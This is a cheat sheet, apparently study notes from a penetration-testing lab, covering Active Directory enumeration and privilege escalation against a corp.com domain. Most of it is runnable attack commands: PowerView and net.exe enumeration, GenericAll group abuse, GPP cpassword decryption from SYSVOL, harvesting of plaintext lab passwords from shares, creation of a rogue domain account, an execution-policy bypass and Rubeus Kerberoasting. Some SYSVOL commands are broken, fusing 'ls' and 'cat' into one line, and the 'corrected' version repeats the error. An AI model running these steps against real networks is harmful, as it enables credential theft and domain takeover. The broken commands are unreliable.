# 🧱 Active Directory Enumeration & Privilege Escalation Cheat Sheet

## 🎯 Scenario Overview
- **Domain**: corp.com
- **Low-priv user**: stephanie
- **RDP access**: ✅
- **Credentials**: LegmanTeamBenzoin!!
- **Host**: Windows 11 (CLIENT75)

---

## 🖥️ RDP Access (Initial Foothold)
```bash
xfreerdp /u:stephanie /d:corp.com /v:192.168.50.75
```
✅ Use RDP over WinRM to avoid **Kerberos Double Hop** issues.

---

## 🔍 Enumeration via `net.exe`

### 👥 List Domain Users
```cmd
net user /domain
```
Output (partial):
`Administrator`, `dave`, `Guest`, `iis_service`, `jeff`, `jeffadmin`, `jen`, `krbtgt`, `pete`, `stephanie`
- 🔎 `jeffadmin` is likely a Domain Admin.
- ⚠️ Avoid brute-forcing `krbtgt`.

### 👤 Detailed User Info
```cmd
net user jeffadmin /domain
```
Shows:
- Group memberships
- Last logon: `9/20/2022`
- 🔥 Member of `Domain Admins` (High-value)

### 👪 List Domain Groups
```cmd
net group /domain
```
Partial output:
- `Domain Admins`, `Enterprise Admins`, `Sales Department`, `Development Department`, `Schema Admins`

### 👥 List Group Members
```cmd
net group "Sales Department" /domain
```
Shows:
- `pete`, `stephanie`

---

## 🧱 PowerShell + .NET-Based AD Enumeration

### 📡 Dynamic LDAP Path Setup
```powershell
$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"
```

### 📋 Dump All AD Objects
```powershell
$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP)
$dirsearcher = New-Object System.DirectoryServices.DirectorySearcher($direntry)
$dirsearcher.FindAll()
```

### 🎯 Enumerate Users Only
```powershell
$dirsearcher.filter = "samAccountType=805306368"
$dirsearcher.FindAll()
```

### 🔍 Groups a User Belongs To
```powershell
$dirsearcher.filter = "name=jeffadmin"
$result = $dirsearcher.FindAll()
foreach ($obj in $result) {
  foreach ($prop in $obj.Properties) {
    $prop.memberof
  }
}
```

### 🧩 Modular Function
```powershell
function LDAPSearch {
  param ([string]$LDAPQuery)
  $PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
  $DN = ([adsi]'').distinguishedName
  $DirectoryEntry = New-Object System.DirectoryServices.DirectoryEntry("LDAP://$PDC/$DN")
  $DirectorySearcher = New-Object System.DirectoryServices.DirectorySearcher($DirectoryEntry, $LDAPQuery)
  return $DirectorySearcher.FindAll()
}
```

---

## ⚡ PowerView: Advanced Enumeration

### 🔄 Setup
```powershell
Import-Module .\PowerView.ps1
```

### 🔍 Enumerate Domain
```powershell
Get-NetDomain
Get-NetUser | select cn
Get-NetGroup | select cn
Get-NetGroup "Sales Department" | select member
```

### 🧠 User Metadata
```powershell
Get-NetUser | select cn,pwdlastset,lastlogon
```

### 🖥️ Enumerate Domain Computers
```powershell
Get-NetComputer | select operatingsystem, dnshostname
```

---

## 🎯 Admin Access & Sessions

### 🔍 Local Admin Access
```powershell
Find-LocalAdminAccess
```

### 👥 Logged On Users
```powershell
Get-NetSession -ComputerName client74
```

### 🛠️ PsLoggedOn
```powershell
.\PsLoggedon.exe \client74
```

---

## 🎯 SPN & Service Account Discovery

### 🔍 Manual SPN Check
```cmd
setspn -L iis_service
```

### 🔍 PowerView SPN Enumeration
```powershell
Get-NetUser -SPN | select samaccountname,serviceprincipalname
```

---

## 🛠️ ACL / ACE Misconfiguration Enumeration

### 🔍 Object ACLs
```powershell
Get-ObjectAcl -Identity "Management Department"
```

### 🎯 SID to Username
```powershell
Convert-SidToName "S-1-5-21-...-1104"
```

### 🧨 PrivEsc (GenericAll Abuse)
```powershell
net group "Management Department" stephanie /add /domain
```

---

## 📁 Domain Share Enumeration

### 🗃️ List Domain Shares
```powershell
Find-DomainShare
```

### 🧪 Investigate SYSVOL
```powershell
ls \dc1.corp.com\sysvol\corp.com\Policiescat \dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml
```
📌 Use `gpp-decrypt` on `cpassword`.

---

## 🔁 Summary Table

| Step | Tool | Purpose |
|------|------|---------|
| Enumerate Users | net user / PowerView | Identify accounts |
| Group Memberships | net group / Get-NetGroup | Lateral pathing |
| SPNs | Get-NetUser -SPN | Kerberoasting targets |
| Sessions | PsLoggedOn / Get-NetSession | Where users are logged in |
| ACLs | Get-ObjectAcl | PrivEsc vectors |
| Shares | Find-DomainShare | Creds, GPP, sensitive files |

---

## ✅ Final Notes
- 🧠 **Always pivot as new users**
- 📚 Document every password/group/user
- 🧼 Clean up (remove accounts, undo abuse)
- 🔁 Combine tools: `net.exe`, PowerView, .NET, `PsLoggedOn`, BloodHound



---

## 🧱 Execution Policy Bypass Tip
```powershell
powershell -ep bypass
.\enumeration.ps1
```
> 🔓 Temporarily allows execution of scripts without changing system-wide policy.

---

## 🧪 Investigating SYSVOL (Corrected Paths)
```powershell
ls \dc1.corp.com\sysvol\corp.com\Policiescat \dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml
```
📌 Found: GPP XML file containing `cpassword` → Decrypt using:
```bash
gpp-decrypt "+bsY0V3d4/KgX3VJdO/vyepPfAN1zMFTiQDApgR92JE"
# => P@$$w0rd
```

---

## 🧠 Custom Function to Dump Group Memberships (Recursive)
```powershell
foreach ($group in $(LDAPSearch -LDAPQuery "(objectCategory=group)")) {
  $group.properties | select {$_.cn}, {$_.member}
}
```
✅ Lists all groups and their direct members. Use recursion to follow nested groups.

---

## 🔎 Additional Enumeration Tips

### 🧠 Domain Admins ≠ Enterprise Admins
- **Domain Admins** → Have rights over the current domain.
- **Enterprise Admins** → Forest-wide privileges across trusted domains.

---

### 🛠️ Session Enum Alt (Legacy/Compat)
```powershell
qwinsta /server:client74
```
✅ Useful when `Get-NetSession` fails due to access denied errors.

---

## 🔐 Plaintext Credentials Found in Shares
📁 File:
```
\FILES04\docshare\docs\do-not-share\start-email.txt
```
📌 Content:
- User: `jeff`
- Password: `HenchmanPutridBonbon11`

---

## 🧨 Abuse via Manual Account Creation
```powershell
net user john abc123! /add /domain
net group "Exchange Windows Permissions" john /add
net localgroup "Remote Management Users" john /add
```
✅ Create a new user and assign powerful group memberships.

---



---

## 🔍 [+] Additional LDAPSearch Queries
```powershell
LDAPSearch -LDAPQuery "(samAccountType=805306368)"
LDAPSearch -LDAPQuery "(objectClass=group)"
```

---

## 🖥️ [+] Detailed Computer OS Enumeration
```powershell
Get-NetComputer | select dnshostname,operatingsystem,operatingsystemversion
```

---

## ⚙️ [+] Troubleshooting Session Enumeration
```powershell
Get-Acl -Path HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\DefaultSecurity\
```

---

## 👤 [+] User Session Discovery (Alt Method)
```powershell
qwinsta /server:client74
```

---

## 🔐 [+] PsLoggedOn Sessions (SysInternals)
```powershell
.\PsLoggedon.exe \\client74
```

---

## 🔎 [+] SPN & Service Account Discovery (Expanded)
```powershell
Get-DomainUser -SPN
nslookup web04.corp.com
```

---

## 🧱 [+] ACL Dumping & SID Translation
```powershell
Get-ObjectAcl -Identity stephanie
Get-ObjectAcl -Identity "Management Department" | ? { $_.ActiveDirectoryRights -eq "GenericAll" } | select SecurityIdentifier, ActiveDirectoryRights
Convert-SidToName S-1-5-...-1104
"S-1-...", "S-1-..." | Convert-SidToName
```

---

## 🔁 [+] Privesc Cleanup & Verification
```powershell
net group "Management Department" stephanie /del /domain
Get-NetGroup "Management Department" | select member
```

---

## 📁 [+] SYSVOL + Custom Share Enumeration (Full Commands)
```powershell
ls \\dc1.corp.com\sysvol\corp.com\
ls \\dc1.corp.com\sysvol\corp.com\Policies\oldpolicy
cat \\dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml

ls \\FILES04\docshare\docs\do-not-share\
cat \\FILES04\docshare\docs\do-not-share\start-email.txt
```

---

## 🧠 [+] Admin Hunter Utilities
```powershell
Invoke-UserHunter
Invoke-AdminHunter
net localgroup Administrators /domain
```

---

## 🧨 [+] Kerberoasting Hash Dump (Rubeus)
```powershell
Rubeus.exe kerberoast /format:hashcat
```

---

